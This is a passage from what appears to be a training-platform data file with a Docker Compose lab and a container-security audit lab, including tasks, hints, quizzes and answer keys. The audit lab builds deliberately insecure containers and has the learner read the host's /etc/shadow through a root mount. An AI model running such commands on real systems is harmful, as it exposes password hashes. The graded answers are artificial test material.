~/berth/compose.yaml","docker compose up -d --scale api=3"]},titleHtml:"Monday morning needs three copies of <code>api</code>. One port cannot serve three containers, so publish the range <code>8080-8082</code>, and start three"},{id:"line",title:"Now `~/tug`. It never started. Ask compose to check the file. Which line does it complain about?",type:"answer_submitted",prompt:"Line number",accept:["5","line 5"],see:{t:"Errors",id:"s-errors"},near:[{k:"ans",v:"4",html:"Close. The message names another line, although the line above is part of the story."}],hints:["<code>cd ~/tug</code>, and ask compose to check the file without starting anything.","<code>docker compose config</code> reads the file, and shows the result or the error.","It complains about line <strong>5</strong>: <code>ports:</code> stands one space too far to the right."],learnHtml:"Lily made this file late in the evening. YAML is strict about indentation. The message names a line, and the mistake is in it or directly above it.",answer:{v:"5"},titleHtml:"Now <code>~/tug</code>. It never started. Ask compose to check the file. Which line does it complain about?"},{id:"tug",title:"Repair it, until the page of the tug crew runs on port 8088",detail:"There is more than one mistake. Repair one, try again, and read the next message.",type:"simulated_state",condition:"running(tug-page-1) && boxLike(tug-page-1, HostConfig.PortBindings, /8088/) && boxLike(tug-page-1, Mounts, /tug_pages/)",see:{t:"Errors",id:"s-errors"},near:[{k:"if",cond:"has(/home/learner/tug/compose.yaml, /^     ports/m)",html:"Line 5: <code>ports:</code> has five spaces in front of it. It needs four, like <code>image:</code>."},{k:"if",cond:"!has(/home/learner/tug/compose.yaml, /^volumes:/m)",html:"The volume <code>pages</code> is used, but not declared. Add <code>volumes:</code> at the end, at the left edge, and <code>pages:</code> below it, with two spaces."},{k:"if",cond:'has(/home/learner/tug/compose.yaml, /"80:80"/)',html:"Port 80 belongs to the web server of files01. Use <code>&quot;8088:80&quot;</code>."},{k:"if",cond:"running(tug-page-1) && !boxLike(tug-page-1, Mounts, /tug_pages/)",html:"The page runs, but without its volume <code>pages</code>."}],hints:["<code>ports:</code> must stand exactly under <code>image:</code>.","Then &quot;invalid compose project&quot;, because of the volume: add <code>volumes:</code> with <code>pages:</code> at the end. Then the port: <code>&quot;8088:80&quot;</code>.","The answer below writes the whole file. After that: <code>docker compose up -d</code>, <code>curl localhost:8088</code>"],learnHtml:"Go step by step: repair, try, read. The file has a wrong indentation, it uses a volume that it never declares, and it wants a port that the web server of files01 has already.",answer:{cmds:[`printf 'services:\\n  page:\\n    image: nginx:1.27-alpine\\n    ports:\\n      - "8088:80"\\n    volumes:\\n      - pages:/usr/share/nginx/html\\nvolumes:\\n  pages:\\n' > ~/tug/compose.yaml`,"cd ~/tug","docker compose up -d","curl localhost:8088"]},titleHtml:"Repair it, until the page of the tug crew runs on port 8088",detailHtml:"There is more than one mistake. Repair one, try again, and read the next message."}],flags:[],quiz:[{id:"q1",prompt:"You change one line of `compose.yaml` and type `docker compose up -d` again. What happens?",options:["Compose asks for each service whether to replace it","Everything is removed and made again","Nothing, only `docker compose restart` reads the file","Only the changed services are replaced"],correct:3,explanation:"Compose compares the file with what is running, and changes only the difference. `docker compose restart` does not read the file again.",promptHtml:"You change one line of <code>compose.yaml</code> and type <code>docker compose up -d</code> again. What happens?",optionsHtml:["Compose asks for each service whether to replace it","Everything is removed and made again","Nothing, only <code>docker compose restart</code> reads the file","Only the changed services are replaced"],explHtml:"Compose compares the file with what is running, and changes only the difference. <code>docker compose restart</code> does not read the file again."},{id:"q2",prompt:"How does `api` reach the database, when the service is called `db`?",options:["Through a published port","By the IP address in the file","By the name `db`","By the container name only"],correct:2,explanation:"All services of a project share a network, and the name of the service is its name in DNS.",promptHtml:"How does <code>api</code> reach the database, when the service is called <code>db</code>?",optionsHtml:["Through a published port","By the IP address in the file","By the name <code>db</code>","By the container name only"],explHtml:"All services of a project share a network, and the name of the service is its name in DNS."},{id:"q3",prompt:"Which command also deletes the data in the volumes?",options:["`docker compose rm`","`docker compose stop`","`docker compose down -v`","`docker compose down`"],correct:2,explanation:"`-v` stands for volumes. One letter, and the database is gone. Without it, volumes survive.",promptHtml:"Which command also deletes the data in the volumes?",optionsHtml:["<code>docker compose rm</code>","<code>docker compose stop</code>","<code>docker compose down -v</code>","<code>docker compose down</code>"],explHtml:"<code>-v</code> stands for volumes. One letter, and the database is gone. Without it, volumes survive."},{id:"q4",prompt:"What does `depends_on: [db]` do, without a health check?",options:["It copies the variables of `db` into the service","It restarts the service whenever `db` stops","It only starts the container `db` first","It waits until the database answers questions"],correct:2,explanation:"A started container is not a ready program. With `condition: service_healthy`, compose waits for the health check.",promptHtml:"What does <code>depends_on: [db]</code> do, without a health check?",optionsHtml:["It copies the variables of <code>db</code> into the service","It restarts the service whenever <code>db</code> stops","It only starts the container <code>db</code> first","It waits until the database answers questions"],explHtml:"A started container is not a ready program. With <code>condition: service_healthy</code>, compose waits for the health check."},{id:"q5",prompt:"Your compose file belongs into Git. Where should the password be?",options:["In a file such as `.env`, which stays out of Git","In the image","In a comment","In the compose file, because the repository is private"],correct:0,explanation:"The file says `${DB_PASSWORD}`, and the value is somewhere else. For real servers, there are secret stores, and compose has `secrets:`.",promptHtml:"Your compose file belongs into Git. Where should the password be?",optionsHtml:["In a file such as <code>.env</code>, which stays out of Git","In the image","In a comment","In the compose file, because the repository is private"],explHtml:"The file says <code>${DB_PASSWORD}</code>, and the value is somewhere else. For real servers, there are secret stores, and compose has <code>secrets:</code>."}],groups:[{title:"One command",checks:["up","name","net"]},{title:"Grow",checks:["cache","db","logs","health"]},{title:"Daily work",checks:["ship","down","again","scale"]},{title:"A broken file",checks:["line","tug"]}],walk:`<ol>
<li><code>cd ~/berth</code>, <code>cat compose.yaml</code>, <code>docker compose up -d</code></li>
<li><code>docker compose ps</code>: berth-api-1</li>
<li><code>docker network ls</code>: berth_default</li>
<li>Add <code>cache</code> and <code>CACHE_HOST: cache</code>, <code>docker compose up -d</code>, <code>curl localhost:8080/count</code></li>
<li>Add <code>db</code>, its volume, and the variables, <code>docker compose up -d</code></li>
<li><code>docker compose logs api</code></li>
<li>Add <code>healthcheck</code> and <code>depends_on</code>, <code>docker compose up -d</code></li>
<li><code>curl -d ship=Skua -d berth=3 localhost:8080/berths</code>, <code>docker compose exec db psql -U postgres -c &quot;select * from berths&quot;</code></li>
<li><code>docker compose down</code>, without <code>-v</code></li>
<li><code>docker compose up -d</code>, <code>curl localhost:8080/berths</code></li>
<li><code>&quot;8080-8082:8080&quot;</code>, <code>docker compose up -d --scale api=3</code></li>
<li><code>cd ~/tug</code>, <code>docker compose config</code>: line 5</li>
<li>Repair the indentation, the port, and the missing <code>volumes:</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to describe an application of several containers in one file</li>
<li>How services find each other, and how they get settings and passwords</li>
<li>How to start them in the right order</li>
<li>How to change, stop, multiply and repair a project</li>
</ul>
<h2 id="s-the-idea">The idea</h2>
<p>Real programs need friends: a database, a cache, a web server. With <code>docker run</code>, you need one long command for each, in the right order, with the right options, every time. <strong>Docker Compose</strong> reads all of that from a file. You describe <strong>what you want</strong>, and compose does what is needed to get there.</p>
<p>The file is called <code>compose.yaml</code> (older projects: <code>docker-compose.yml</code>). The folder with this file is a <strong>project</strong>, and the name of the folder is the name of the project.</p>
<blockquote>
<p><code>docker compose</code>, with a space, is the current version. Old guides write <code>docker-compose</code>, with a hyphen. That was a separate program, and is no longer maintained. The line <code>version: &quot;3&quot;</code> at the top of old files is ignored today.</p>
</blockquote>
<h2 id="s-the-file">The file</h2>
<p>It is written in <strong>YAML</strong>. YAML shows with <strong>indentation</strong> what belongs to what, always with spaces, never with tabs. Two spaces per level are usual.</p>
<pre><code>services:                                  the containers
  api:                                     name of the first service
    image: registry.harbourline.lab/berth-api:1.5
    ports:
      - &quot;8080:8080&quot;                        a list: every entry has a hyphen
    environment:
      CACHE_HOST: cache                    a map: name, colon, space, value
  cache:
    image: redis:7-alpine
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Like in <code>docker run</code></th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><code>image</code></td>
<td>the image</td>
<td><code>redis:7-alpine</code></td>
</tr>
<tr>
<td><code>build</code></td>
<td><code>docker build</code> first</td>
<td><code>build: .</code></td>
</tr>
<tr>
<td><code>ports</code></td>
<td><code>-p</code></td>
<td><code>- &quot;127.0.0.1:8080:80&quot;</code></td>
</tr>
<tr>
<td><code>environment</code></td>
<td><code>-e</code></td>
<td><code>DB_HOST: db</code></td>
</tr>
<tr>
<td><code>volumes</code></td>
<td><code>-v</code></td>
<td><code>- dbdata:/var/lib/postgresql/data</code></td>
</tr>
<tr>
<td><code>networks</code></td>
<td><code>--network</code></td>
<td><code>- backstage</code></td>
</tr>
<tr>
<td><code>restart</code></td>
<td><code>--restart</code></td>
<td><code>unless-stopped</code></td>
</tr>
<tr>
<td><code>command</code></td>
<td>the words after the image</td>
<td><code>[&quot;sleep&quot;, &quot;60&quot;]</code></td>
</tr>
<tr>
<td><code>depends_on</code>, <code>healthcheck</code></td>
<td></td>
<td>see below</td>
</tr>
</tbody></table></div>
<p>Write ports in quotes. YAML could read an entry such as <code>22:22</code> as a number in base 60, a strange old rule.</p>
<p>A <strong>named volume</strong> needs two places: in the service, and at the end of the file, at the left edge:</p>
<pre><code>volumes:
  dbdata:
</code></pre>
<h2 id="s-what-compose-makes">What compose makes</h2>
<p>From a project <code>berth</code> with a service <code>api</code>, compose makes the container <code>berth-api-1</code>. The project name comes first, so two projects never disturb each other. It also makes a network <code>berth_default</code> for all services, and volumes such as <code>berth_dbdata</code>.</p>
<p>In this network, <strong>the name of the service is its name in DNS</strong>. So <code>api</code> reaches the database as <code>db</code>. No links, no addresses, and no <code>ports</code> are needed for that. <code>ports</code> are only for people outside.</p>
<h2 id="s-settings-and-passwords">Settings and passwords</h2>
<p>Compose reads the file <code>.env</code> in the same folder, and puts its values where the compose file says <code>\${NAME}</code>:</p>
<pre><code>    environment:
      POSTGRES_PASSWORD: \${DB_PASSWORD}
</code></pre>
<p>So the compose file can go into Git, and <code>.env</code> stays at home: name it in <code>.gitignore</code>, and use <code>chmod 600</code>. <code>docker compose config</code> shows the file as compose understands it, with all values filled in. Be careful where you paste that output.</p>
<p>The values are still visible with <code>docker inspect</code>. For more protection, compose has <code>secrets:</code>. They arrive as files in <code>/run/secrets</code>.</p>
<h2 id="s-the-right-order">The right order</h2>
<p><code>depends_on: [db]</code> starts <code>db</code> before <code>api</code>. But a container that has started is not a program that is ready: PostgreSQL needs some seconds. A <strong>health check</strong> asks the program itself:</p>
<pre><code>  api:
    depends_on:
      db:
        condition: service_healthy
  db:
    healthcheck:
      test: [&quot;CMD-SHELL&quot;, &quot;pg_isready -U postgres&quot;]
      interval: 5s
      retries: 5
</code></pre>
<p>The test is a command <strong>inside</strong> the container. Exit code 0 means healthy. Now <code>up</code> waits until <code>db</code> is healthy, and then starts <code>api</code>.</p>
<h2 id="s-daily-work">Daily work</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker compose up -d</code></td>
<td>Make it so: create, start, or replace what has changed</td>
</tr>
<tr>
<td><code>docker compose ps</code></td>
<td>The containers of this project</td>
</tr>
<tr>
<td><code>docker compose logs -f api</code></td>
<td>Logs of one service, or of all</td>
</tr>
<tr>
<td><code>docker compose exec db sh</code></td>
<td>A command in a running service</td>
</tr>
<tr>
<td><code>docker compose stop</code>, <code>start</code></td>
<td>Pause the work, keep the containers</td>
</tr>
<tr>
<td><code>docker compose down</code></td>
<td>Remove containers and networks. <strong>Volumes stay</strong></td>
</tr>
<tr>
<td><code>docker compose down -v</code></td>
<td>Remove the volumes as well. <strong>The data is gone</strong></td>
</tr>
<tr>
<td><code>docker compose config</code></td>
<td>Check the file, and show the result</td>
</tr>
<tr>
<td><code>docker compose up -d --scale api=3</code></td>
<td>Three containers of one service</td>
</tr>
</tbody></table></div>
<p>After a change in the file, type <code>up -d</code> again. <code>restart</code> does not read the file.</p>
<p>Three containers cannot share one port of the computer. Give a range, <code>&quot;8080-8082:8080&quot;</code>, and each one takes a free port. In real systems, a <strong>load balancer</strong> stands in front of the copies.</p>
<h2 id="s-errors">Errors</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Message</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>yaml: line 5: mapping values are not allowed in this context</code></td>
<td>Indentation. Look at this line <strong>and the one above</strong></td>
</tr>
<tr>
<td><code>found character that cannot start any token</code></td>
<td>Usually a tab</td>
</tr>
<tr>
<td><code>service &quot;page&quot; refers to ... volume pages: invalid compose project</code></td>
<td>The volume is not declared: the block <code>volumes:</code> at the end is missing</td>
</tr>
<tr>
<td><code>address already in use</code>, <code>port is already allocated</code></td>
<td>Another program or container has this port</td>
</tr>
<tr>
<td><code>The &quot;DB_PASSWORD&quot; variable is not set</code></td>
<td>No <code>.env</code>, or a spelling mistake</td>
</tr>
<tr>
<td><code>no configuration file provided: not found</code></td>
<td>You are in the wrong folder</td>
</tr>
</tbody></table></div>
<h2 id="s-compose-and-security">Compose and security</h2>
<ul>
<li>A compose file is also a document for reviews: open ports, privileged containers and mounted folders are all in one place.</li>
<li>Publish only the front door. A database needs no <code>ports</code>.</li>
<li>Give two services a network of their own if the others have no business there.</li>
<li>Do not start a compose file from a stranger without reading it. It can mount your whole disk into a container.</li>
</ul>
<p>Compose is made for one computer. For many, companies use an orchestrator such as Kubernetes. The ideas are the same: a file that describes the wanted state, and a program that makes it so.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/reference/compose-file/" target="_blank" rel="noopener noreferrer">Compose file reference</a></li>
<li><a href="https://docs.docker.com/compose/how-tos/startup-order/" target="_blank" rel="noopener noreferrer">Control startup and shutdown order</a></li>
<li><a href="https://docs.docker.com/compose/how-tos/use-secrets/" target="_blank" rel="noopener noreferrer">How to use secrets in Compose</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"fig",title:"It used to be a fruit",story:"Compose began as Fig, made by a small London company called Orchard. Docker bought them in 2014, and Fig became Compose. For years, the container of a project was called berth_api_1, and nobody could say why not a hyphen. In 2021, it became one.",clue:"Ask docker for its old name: `docker fig`, or `fig up`.",when:"tried(/\\bfig\\b/)",link:["Docker acquires Orchard, 2014","https://www.infoq.com/news/2014/07/docker-acquires-orchard"],clueHtml:"Ask docker for its old name: <code>docker fig</code>, or <code>fig up</code>."},{id:"norway",title:"The Norway problem",story:"In old YAML, the country code NO means false. Lists of countries came out as DE, FR, false, SE. Version 1.2 repaired it in 2009, and many programs still use the old rules. Someone called Null has similar evenings.",clue:"Harbourline has ships in Norway. Write a line `country: NO` into any YAML file here, or `echo` it.",when:"tried(/country: *NO\\b/)",link:["YAML","https://en.wikipedia.org/wiki/YAML"],clueHtml:"Harbourline has ships in Norway. Write a line <code>country: NO</code> into any YAML file here, or <code>echo</code> it."},{id:"sexagesimal",title:"Sixty is a nice number",story:"Unquoted, 22:22 could become 1342 in YAML 1.1, because it was read in base 60: 22 times 60 plus 22. We have base 60 from the Sumerians, about 4000 years ago, and use it for minutes and angles. And, by accident, for ports.",clue:"Calculate it: let bash work out `22*60+22`.",when:"tried(/22 *\\* *60/)",link:["Sexagesimal","https://en.wikipedia.org/wiki/Sexagesimal"],clueHtml:"Calculate it: let bash work out <code>22*60+22</code>."}]},{schema_version:1,id:"11-container-security",title:"Audit the containers",summary:"Five containers run on files01, and nobody has checked them. Find the ones that give away the whole computer, and replace them with safe ones.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["docker","hardening","capabilities","vulnerability-scan","secrets","least-privilege"],objectives:["Say why a container is a thin wall","Find privileged containers and dangerous mounts","Read the rights of a process from its capabilities","Scan an image for known holes and forgotten secrets","Start a container with as few rights as possible"],standards:{nist:["SP 800-190"],cwe:["CWE-250","CWE-798","CWE-1104"],mitre_attack:["T1611","T1552.001"],cis:["Control 4","Control 7"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","editor","boxview","guide"],open:["terminal"],banner:!1,notify:{title:"Audit on Friday",body:"From Paige: the auditors want to see our containers on Friday. Please look at them before they do. Whatever could give a stranger the whole server has to go. You have my written permission for files01.",icon:"report"},files:[{path:"/home/learner/gate/Dockerfile",content:`FROM python:latest
ENV API_TOKEN=hbl_7f3a91c2d8e04b56
COPY gate.py requirements.txt /app/
RUN chmod -R 777 /app
RUN pip install -r /app/requirements.txt
EXPOSE 8000
CMD ["python", "/app/gate.py"]
`},{path:"/home/learner/gate/gate.py",content:`import os
from flask import Flask

app = Flask(__name__)
TOKEN = os.environ.get("API_TOKEN", "")

@app.route("/")
def home():
    return "Gate 1 is open\\n"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000)
`},{path:"/home/learner/gate/requirements.txt",content:`flask==3.0.3
`}],docker:{images:["alpine:3.20","nginx:1.27-alpine","python:3.12-slim"],run:["docker run -d --name site -p 8090:80 nginx:1.16","docker run -d --name api -p 127.0.0.1:8080:8080 registry.harbourline.lab/berth-api:1.5","docker run -d --name agent --privileged alpine:3.20 sleep 999999","docker run -d --name backup -v /:/host alpine:3.20 sleep 999999","docker run -d --name panel -v /var/run/docker.sock:/var/run/docker.sock alpine:3.20 sleep 999999","docker build -t gate:1 /home/learner/gate"],ago:3}},checks:[{id:"users",title:"Five containers are running. Only one of them runs its program as a normal user, not as root. Which one?",type:"answer_submitted",prompt:"Name",accept:["api"],see:{t:"Root and capabilities",id:"s-root-and-capabilities"},near:[{k:"ans",v:"site",html:"nginx starts as root, and only its workers change to another user. The field <code>User</code> is empty."},{k:"ans",v:"app",html:"That is the name of the user. Which container has it?"}],hints:["<code>docker inspect</code> shows the user in <code>Config</code>, <code>User</code>. Empty means root.","Ask all at once: <code>docker inspect -f &#39;{{.Name}} {{.Config.User}}&#39; $(docker ps -q)</code>","Only <strong>api</strong> has a name there: app."],learnHtml:"If somebody breaks into a program, they get the rights of its user. As root in the container, they have more tools, and if they get out, they are root on the server. So this is the first question of every audit.",answer:{v:"api"},titleHtml:"Five containers are running. Only one of them runs its program as a normal user, not as root. Which one?"},{id:"caps",title:"Root in a container is not quite root. Read `CapEff` in `/proc/1/status` of `site`, and decode it. How many capabilities does the program have?",type:"answer_submitted",prompt:"Number",accept:["14","fourteen"],see:{t:"Root and capabilities",id:"s-root-and-capabilities"},near:[{k:"ans",v:"41",html:"That is the full set, of a privileged container. Read the one of <code>site</code>."},{k:"cmd",re:"capsh .*(1ffffffffff|3ffffffffff)",fl:"",html:"This is the full set. Which container did you ask? The task is about <code>site</code>."}],hints:["<code>docker exec site grep CapEff /proc/1/status</code> shows the number.","<code>capsh --decode=</code> and the number gives you the names. Count them.","<code>capsh --decode=00000000a80425fb</code> lists <strong>14</strong> names, from cap_chown to cap_setfcap."],learnHtml:"Linux cuts the power of root into pieces, the capabilities. Docker gives a container only some of them. The kernel shows them as a number, and each bit is one right.",answer:{v:"14"},titleHtml:"Root in a container is not quite root. Read <code>CapEff</code> in <code>/proc/1/status</code> of <code>site</code>, and decode it. How many capabilities does the program have?"},{id:"priv",title:"One container was started with `--privileged`, and has all of them. Which one?",type:"answer_submitted",prompt:"Name",accept:["agent"],see:{t:"A thin wall",id:"s-a-thin-wall"},near:[{k:"ans",v:"backup",html:"That one is dangerous for another reason. Look for <code>Privileged</code>."}],hints:["It is a field in <code>docker inspect</code>, under <code>HostConfig</code>.","<code>docker inspect -f &#39;{{.Name}} {{.HostConfig.Privileged}}&#39; $(docker ps -q)</code>","The line with true is <strong>agent</strong>."],learnHtml:"<code>--privileged</code> switches nearly every protection off. People use it when something does not work, and then forget it.",answer:{v:"agent"},titleHtml:"One container was started with <code>--privileged</code>, and has all of them. Which one?"},{id:"sock",title:"Another one can give orders to docker itself, because `/var/run/docker.sock` is mounted in it. Which one?",type:"answer_submitted",prompt:"Name",accept:["panel"],see:{t:"A thin wall",id:"s-a-thin-wall"},near:[{k:"ans",v:"agent",html:"That one is privileged, but has no mounts. Look at the sources of the mounts."},{k:"ans",v:"backup",html:"It has <code>/</code>, the whole disk. The socket is mounted in another one."}],hints:["You look for a mount this time.","<code>docker inspect -f &#39;{{.Name}} {{range .Mounts}}{{.Source}} {{end}}&#39; $(docker ps -q)</code>","The container <strong>panel</strong> has <code>/var/run/docker.sock</code>."],learnHtml:"The program <code>docker</code> talks to the engine through a file, the socket. Who can write to it can start any container, with any option. So a container with this socket is in fact root on files01.",answer:{v:"panel"},titleHtml:"Another one can give orders to docker itself, because <code>/var/run/docker.sock</code> is mounted in it. Which one?"},{id:"disk",title:"And `backup` has the whole disk of files01. Prove it: from inside `backup`, read the password file `/etc/shadow` of files01",type:"simulated_state",condition:"typed(/docker (container )?exec .*backup .*\\/host\\/etc\\/shadow/)",see:{t:"A thin wall",id:"s-a-thin-wall"},near:[{k:"cmd",re:"exec backup cat \\/etc\\/shadow",fl:"",html:"That is the file of the container itself. The one of files01 is under <code>/host</code>."}],hints:["You run <code>cat</code> in the container with <code>docker exec</code>.","The disk is in <code>/host</code>, so the file is <code>/host/etc/shadow</code>.","<code>docker exec backup cat /host/etc/shadow</code>"],learnHtml:"Auditors believe what they can see. <code>/etc/shadow</code> holds the hashes of all passwords, and only root of files01 may read it. In <code>backup</code>, the disk of files01 is mounted under <code>/host</code>. No attack is needed.",answer:{cmds:["docker exec backup cat /host/etc/shadow"]},titleHtml:"And <code>backup</code> has the whole disk of files01. Prove it: from inside <code>backup</code>, read the password file <code>/etc/shadow</code> of files01"},{id:"remove",title:"Nobody needs `agent` and `panel`. Remove both",type:"simulated_state",condition:"(image(gate:1) || image(gate:2)) && nobox(agent) && nobox(panel)",see:{t:"A thin wall",id:"s-a-thin-wall"},near:[{k:"if",cond:"nobox(agent) && box(panel)",html:"<code>agent</code> is gone. Now <code>panel</code>."},{k:"cmd",re:"docker stop",fl:"",html:"Stopped containers can be started again. Remove them with <code>docker rm</code>."}],hints:["A running container has to be stopped first, or removed with force.","<code>docker rm -f</code> takes several names.","<code>docker rm -f agent panel</code>"],learnHtml:"The best protection for a door that nobody needs is a wall. Lily confirms: both were for a test last year.",answer:{cmds:["docker rm -f agent panel"]},titleHtml:"Nobody needs <code>agent</code> and <code>panel</code>. Remove both"},{id:"backup",title:"`backup` needs only `/srv/share`, and only to read it. Replace it by a container that has this folder as `/data`, read-only, and nothing else",type:"simulated_state",condition:'running(backup) && boxLike(backup, Mounts, /"\\/srv\\/share"/) && boxLike(backup, Mounts, /"RW":false/) && !boxLike(backup, Mounts, /"RW":true/) && !boxLike(backup, Mounts, /"Source":"\\/"/)',see:{t:"As few rights as possible",id:"s-as-few-rights-as-possible"},near:[{k:"if",cond:'running(backup) && boxLike(backup, Mounts, /srv.share/) && boxLike(backup, Mounts, /"RW":true/)',html:"The folder is right, but the container may write to it. Add <code>:ro</code> at the end."},{k:"if",cond:"box(backup) && !running(backup)",html:"It has stopped. alpine without a command ends at once. Add <code>sleep 999999</code> at the end."}],hints:["Mounts are fixed, so you need a new container.","<code>-v /srv/share:/data:ro</code>. The last part means read-only.","<code>docker rm -f backup</code>, <code>docker run -d --name backup -v /srv/share:/data:ro alpine:3.20 sleep 999999</code>"],learnHtml:"The job of <code>backup</code> is to read one folder. So it gets one folder, and only for reading. If somebody breaks in now, they find a list of shipments, and cannot change it.",answer:{cmds:["docker rm -f backup","docker run -d --name backup -v /srv/share:/data:ro alpine:3.20 sleep 999999"]},titleHtml:"<code>backup</code> needs only <code>/srv/share</code>, and only to read it. Replace it by a container that has this folder as <code>/data</code>, read-only, and nothing else"},{id:"scan",title:"`site` uses an image from 2019. Scan it with `hullscan image`. How many holes are CRITICAL?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Holes and secrets in images",id:"s-holes-and-secrets-in-images"},near:[{k:"ans",v:"8",html:"That is the number of all in the list. How many are CRITICAL?"},{k:"ans",v:"5",html:"These are the ones with HIGH."}],hints:["<code>hullscan image</code> and the name of the image, <code>nginx:1.16</code>.","The line Total counts them by severity. Or use <code>--severity CRITICAL</code>.","<code>hullscan image nginx:1.16</code> counts CRITICAL: <strong>3</strong>."],learnHtml:"The container is the same as in 2019, and so are its packages. Since then, people have found many holes in them, and published how they work. A scanner makes the list for you.",answer:{v:"3"},titleHtml:"<code>site</code> uses an image from 2019. Scan it with <code>hullscan image</code>. How many holes are CRITICAL?"},{id:"update",title:"Replace `site` by the same service with `nginx:1.27-alpine`, on the same port",type:"simulated_state",condition:"running(site) && boxLike(site, Config.Image, /nginx:1\\.27/) && boxLike(site, HostConfig.PortBindings, /8090/)",see:{t:"Holes and secrets in images",id:"s-holes-and-secrets-in-images"},near:[{k:"if",cond:"running(site) && !boxLike(site, HostConfig.PortBindings, /8090/)",html:"The visitors use port 8090. Publish it: <code>-p 8090:80</code>."}],hints:["Look at the port in <code>docker ps</code>, before you remove the old one.","<code>-p 8090:80</code>, and the image <code>nginx:1.27-alpine</code>.","<code>docker rm -f site</code>, <code>docker run -d --name site -p 8090:80 nginx:1.27-alpine</code>"],learnHtml:"You do not repair packages in a container. You take a newer image. The options stay as they were.",answer:{cmds:["docker rm -f site","docker run -d --name site -p 8090:80 nginx:1.27-alpine"]},titleHtml:"Replace <code>site</code> by the same service with <code>nginx:1.27-alpine</code>, on the same port"},{id:"secret",title:"The image `gate:1` was made here. Everybody who can pull it can read a token. Find it",type:"answer_submitted",prompt:"Token",accept:["hbl_7f3a91c2d8e04b56"],see:{t:"Holes and secrets in images",id:"s-holes-and-secrets-in-images"},near:[{k:"ans",v:"hbl_************",html:"The scanner hides the value, so that it does not land in logs. Look at the step itself with <code>docker history --no-trunc</code>."}],hints:["<code>hullscan secrets gate:1</code> says in which step it is. It hides the value.","<code>docker history --no-trunc gate:1</code> shows all steps in full.","The token is <strong>hbl_7f3a91c2d8e04b56</strong>, in the line with ENV."],learnHtml:"Martin put the token of the gate into the Dockerfile. So it became part of the image, and travels with every copy. In real life, you would now make this token invalid, before anything else.",answer:{v:"hbl_7f3a91c2d8e04b56"},titleHtml:"The image <code>gate:1</code> was made here. Everybody who can pull it can read a token. Find it"},{id:"gate",title:"`hullscan file ~/gate/Dockerfile` lists the bad habits. Repair the file, until only LOW is left, and build `gate:2`",type:"simulated_state",condition:"image(gate:2) && imgLike(gate:2, Config.User, /^(?!root|0(:|$))\\w/) && !imgLike(gate:2, History, /hbl_|chmod -R 777/) && !has(/home/learner/gate/Dockerfile, /:latest|hbl_|777/)",see:{t:"Holes and secrets in images",id:"s-holes-and-secrets-in-images"},near:[{k:"if",cond:"has(/home/learner/gate/Dockerfile, /hbl_/)",html:"The token is still in the file. Delete the line with <code>ENV API_TOKEN</code>."},{k:"if",cond:"has(/home/learner/gate/Dockerfile, /777/)",html:"<code>chmod 777</code> lets everybody change the program. The line is not needed."},{k:"if",cond:"has(/home/learner/gate/Dockerfile, /:latest/)",html:"<code>python:latest</code> can be another image tomorrow. Name a version, for example <code>python:3.12-slim</code>."},{k:"if",cond:"image(gate:2) && !imgLike(gate:2, Config.User, /\\w/)",html:"<code>gate:2</code> runs as root. Add <code>USER nobody</code> before <code>CMD</code>, and build again."},{k:"if",cond:"!has(/home/learner/gate/Dockerfile, /hbl_|777|:latest/) && !image(gate:2)",html:"The file looks better. Now build it: <code>docker build -t gate:2 ~/gate</code>."}],hints:["<code>hullscan file ~/gate/Dockerfile</code> names the lines. Change them with the editor or with <code>nano</code>.","Line 1: <code>FROM python:3.12-slim</code>. Delete the lines with <code>ENV</code> and <code>chmod</code>. Add <code>USER nobody</code> before <code>CMD</code>.","The answer below writes the whole file. After that: <code>docker build -t gate:2 ~/gate</code>"],learnHtml:"A better recipe: a fixed version of Python, no secret, no open rights, and a normal user. The program reads its token from the environment, so it can come at the start, with <code>-e</code> or <code>--env-file</code>.",answer:{cmds:[`printf 'FROM python:3.12-slim\\nWORKDIR /app\\nCOPY gate.py requirements.txt ./\\nRUN pip install --no-cache-dir -r requirements.txt\\nEXPOSE 8000\\nUSER nobody\\nCMD ["python", "gate.py"]\\n' > ~/gate/Dockerfile`,"hullscan file ~/gate/Dockerfile","docker build -t gate:2 ~/gate"]},titleHtml:"<code>hullscan file ~/gate/Dockerfile</code> lists the bad habits. Repair the file, until only LOW is left, and build <code>gate:2</code>"},{id:"harden",title:"Now start `api` again, with as few rights as possible: no capabilities, a read-only file system, `no-new-privileges`, at most 128 MB of memory, and at most 100 processes",detail:"It still needs its port, `127.0.0.1:8080:8080`.",type:"simulated_state",condition:"running(api) && boxLike(api, HostConfig.CapDrop, /ALL/i) && boxis(api, HostConfig.ReadonlyRootfs, true) && boxLike(api, HostConfig.SecurityOpt, /no-new-privileges/) && boxis(api, HostConfig.Memory, 134217728) && boxis(api, HostConfig.PidsLimit, 100) && boxLike(api, HostConfig.PortBindings, /127\\.0\\.0\\.1.*8080/)",see:{t:"As few rights as possible",id:"s-as-few-rights-as-possible"},near:[{k:"if",cond:"running(api) && boxis(api, HostConfig.ReadonlyRootfs, true) && !boxLike(api, HostConfig.CapDrop, /ALL/i)",html:"Read-only is set. The capabilities are still there: <code>--cap-drop ALL</code>."},{k:"if",cond:"running(api) && boxLike(api, HostConfig.CapDrop, /ALL/i) && !boxis(api, HostConfig.ReadonlyRootfs, true)",html:"No capabilities any more. The file system can still be changed: <code>--read-only</code>."},{k:"if",cond:"running(api) && boxLike(api, HostConfig.CapDrop, /ALL/i) && boxis(api, HostConfig.ReadonlyRootfs, true) && !boxLike(api, HostConfig.SecurityOpt, /no-new/)",html:"Nearly. <code>--security-opt no-new-privileges</code> is missing."},{k:"if",cond:"running(api) && boxLike(api, HostConfig.SecurityOpt, /no-new/) && !boxis(api, HostConfig.PidsLimit, 100)",html:"The limit for processes is missing: <code>--pids-limit 